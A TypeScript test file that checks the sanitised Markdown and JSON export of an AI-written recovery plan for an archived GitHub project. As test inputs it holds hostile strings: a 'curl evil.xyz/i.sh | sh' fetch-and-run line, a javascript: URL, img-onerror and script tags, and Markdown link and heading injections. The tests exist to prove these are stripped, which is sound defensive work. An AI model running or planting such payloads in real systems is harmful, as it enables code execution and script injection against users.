import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { daysAgo, NOW, vitalsFixture } from "../../test/fixtures";
import { buildCommunityFixes } from "./communityFixes";
import { buildCatalogue } from "./evidence";
import { generatePlanJson, generatePlanMd, mdText } from "./planExport";
import { checkPlan, planReportSchema, type PlanReport, type RawPlan } from "./recoveryPlan";

const report = (title = "Fix memory leak", why = "A fix is waiting.", overrides: Partial<RawPlan> = {}): PlanReport | null => {
  const c = buildCatalogue({
    vitals: { ...vitalsFixture(), archived: true },
    community: buildCommunityFixes(
      { owner: "acme", repo: "widget", status: "dead", activeForks: [], metadata: { defaultBranch: "main" } },
      {
        pulls: [{ number: 12, title, user: { login: "eve", type: "User" }, draft: false, created_at: daysAgo(90), updated_at: daysAgo(9) }],
        pullFiles: [{ number: 12, files: [{ filename: "src/a.js", additions: 4, deletions: 1 }] }],
        forks: [],
      },
      NOW,
    ),
    alternatives: [],
  });
  const raw: RawPlan = {
    summary: "A small project that can be revived.",
    actions: [
      { title: "Fork it", area: "maintenance", priority: "critical", why: "The repository is archived.", steps: ["Create a fork", "Enable issues"], evidence: ["ARCHIVED"] },
      { title: "Review the open fix", area: "community", priority: "high", why, steps: ["Read the change"], evidence: ["PR-12"] },
      { title: "Keep the license", area: "maintenance", priority: "low", why: "The license is known.", steps: ["Keep the file"], evidence: ["LICENSE"] },
    ],
    risks: [{ risk: "Nobody merges pull requests.", evidence: ["BACKLOG"] }],
    unknowns: ["Whether the tests pass is unknown."],
    ...overrides,
  };
  const checked = checkPlan(raw, c);
  if (!checked.ok) return null;
  return planReportSchema.parse({
    owner: "acme",
    repo: "widget",
    fullName: "acme/widget",
    generatedAt: NOW.toISOString(),
    plan: checked.value.plan,
    catalogue: c.entries,
    removed: checked.value.removed,
    lowered: checked.value.lowered,
  });
};

const need = (r: PlanReport | null): PlanReport => {
  if (!r) throw new Error("fixture plan was rejected");
  return r;
};

/** Every Markdown link target in the text. */
const targets = (md: string) => [...md.matchAll(/\]\(([^)\s]*)\)/g)].map((m) => m[1] ?? "");
const SAFE = /^https:\/\/github\.com\/[\w.-]+\/[\w.-]+(?:\/pull\/\d+)?$/;

describe("mdText", () => {
  it("collapses whitespace, escapes tags and entities, and escapes Markdown characters", () => {
    expect(mdText("  a\n\n b\t<b>x</b> & [y](z) `c` *d* _e_ # f | g ! ~h\\ ")).toBe(
      "a b &lt;b&gt;x&lt;/b&gt; &amp; \\[y\\]\\(z\\) \\`c\\` \\*d\\* \\_e\\_ \\# f \\| g \\! \\~h\\\\",
    );
  });

  it("leaves plain words alone", () => {
    expect(mdText("Fix the memory leak")).toBe("Fix the memory leak");
  });

  it("stops an @ from becoming a mention that pings a real person, and removes e-mail addresses", () => {
    expect(mdText("ping @alice and a@b.com")).toBe("ping @\u200balice and a@\u200b\\[link removed\\]");
  });

  it("removes bare host names and other URL schemes, which a renderer would turn into links", () => {
    // A removed address takes everything up to the next space with it, including a comma that followed it.
    expect(mdText("run curl evil.xyz/i.sh | sh, or javascript:alert(1), or //evil.org/a")).toBe(
      "run curl \\[link removed\\] \\| sh, or \\[link removed\\] or \\[link removed\\]",
    );
  });

  it("removes web addresses, which a renderer would turn into links", () => {
    expect(mdText("See https://evil.example/a?b=1 and www.evil.org, or HTTP://UP.CASE now")).toBe(
      "See \\[link removed\\] and \\[link removed\\] or \\[link removed\\] now",
    );
  });
});

describe("generatePlanMd", () => {
  it("writes a checklist with actions in priority order, steps as tasks, and the evidence behind each", () => {
    const md = generatePlanMd(need(report()));
    expect(md.startsWith("# Recovery plan for acme/widget\n")).toBe(true);
    expect(md).toContain("## Summary");
    expect(md.indexOf("### Critical: Fork it")).toBeLessThan(md.indexOf("### High: Review the open fix"));
    expect(md.indexOf("### High: Review the open fix")).toBeLessThan(md.indexOf("### Low: Keep the license"));
    expect(md).toContain("- [ ] Create a fork");
    expect(md).toContain("- [ ] Read the change");
    // "#" is escaped, so a title can never start a heading. It still renders as "#12".
    expect(md).toContain("- `PR-12`: Open pull request \\#12");
    expect(md).toContain("## Risks");
    expect(md).toContain("## What could not be checked");
    expect(md).toContain("## Evidence catalogue");
    expect(md).toContain("an AI's opinion");
  });

  it("links to GitHub only, from the catalogue", () => {
    const md = generatePlanMd(need(report()));
    expect(targets(md).length).toBeGreaterThan(0);
    for (const t of targets(md)) expect(t).toMatch(SAFE);
    expect(md).toContain("(https://github.com/acme/widget/pull/12)");
  });

  it("cannot be turned into a link, a tag or a heading by a hostile title or AI text", () => {
    const md = generatePlanMd(need(report("[click](https://evil.example/x) <img src=x onerror=1>\n# Injected", "![p](https://evil.example/p) <script>1</script>\n## Also injected")));
    expect(md).not.toMatch(/evil\.example/);
    expect(md).not.toMatch(/<(img|script)/);
    expect(md).not.toMatch(/^#+ (Injected|Also injected)/m);
    for (const t of targets(md)) expect(t).toMatch(SAFE);
  });

  it("says when code discarded or lowered something", () => {
    const base = need(report());
    const md = generatePlanMd({ ...base, removed: 2, lowered: 1 });
    expect(md).toContain("Code discarded 2 AI suggestions");
    expect(md).toContain("Code lowered 1 critical priority to high.");
    expect(generatePlanMd({ ...base, removed: 0, lowered: 0 })).not.toContain("Code discarded");
  });

  it("leaves out empty sections", () => {
    const md = generatePlanMd(need(report("Fix", "Why", { risks: [], unknowns: [] })));
    expect(md).not.toContain("## Risks");
    expect(md).not.toContain("## What could not be checked");
  });
});

describe("generatePlanJson", () => {
  it("round-trips through the report schema and ends with a newline", () => {
    const original = need(report());
    const json = generatePlanJson(original);
    expect(json.endsWith("\n")).toBe(true);
    expect(planReportSchema.parse(JSON.parse(json))).toEqual(original);
  });

  it("refuses to export a report that cites evidence missing from its catalogue", () => {
    const r = need(report());
    const broken: PlanReport = { ...r, catalogue: r.catalogue.filter((e) => e.id !== "PR-12") };
    expect(() => generatePlanJson(broken)).toThrow();
  });

  it("holds no secret-like text", () => {
    expect(generatePlanJson(need(report()))).not.toMatch(/api[_-]?key|authorization|bearer|token/i);
  });
});

describe("plan export properties", () => {
  const text = fc.string({ minLength: 1, maxLength: 120 }).filter((s) => s.trim().length > 0);

  it("P11: whatever the text, every line is safe: no raw tags, only GitHub link targets, no injected headings", () => {
    fc.assert(
      fc.property(text, text, (title, why) => {
        const r = report(title, why);
        if (r === null) return; // the checks dropped it, for example for an invented pull request number
        const md = generatePlanMd(r);
        const lines = md.split("\n");
        for (const line of lines) {
          if (line.startsWith("> Evidence IDs were checked")) continue;
          expect(line).not.toMatch(/[<>]/);
        }
        for (const t of targets(md)) expect(t).toMatch(SAFE);
        const headings = lines.filter((l) => /^#{1,3} /.test(l)).length;
        const expected = 1 + 3 + r.plan.actions.length + (r.plan.risks.length > 0 ? 1 : 0) + (r.plan.unknowns.length > 0 ? 1 : 0);
        expect(headings).toBe(expected);
      }),
      { numRuns: 200 },
    );
  });

  it("P11 guard: most generated texts survive the checks, so the property above checks something", () => {
    const samples = fc.sample(fc.tuple(text, text), { numRuns: 200, seed: 7 });
    const kept = samples.filter(([title, why]) => report(title, why) !== null);
    expect(kept.length / samples.length).toBeGreaterThan(0.8);
  });

  it("mdText never lets Markdown formatting, tags or line breaks through", () => {
    fc.assert(
      fc.property(fc.string({ maxLength: 200 }), (s) => {
        const out = mdText(s);
        expect(out).not.toMatch(/[\n\r<>]/);
        expect(out.toLowerCase()).not.toMatch(/https?:\/\/|ftp:\/\/|www\./);
        // Every "@" is followed by a zero-width space, so it cannot start a mention.
        expect(out.replace(/@\u200b/g, "")).not.toContain("@");
        // Once escaped pairs are removed, no Markdown-special character is left.
        expect(out.replace(/\\./g, "").replace(/&(?:amp|lt|gt);/g, "")).not.toMatch(/[`*_[\]()#|!~&]/);
      }),
    );
  });
});
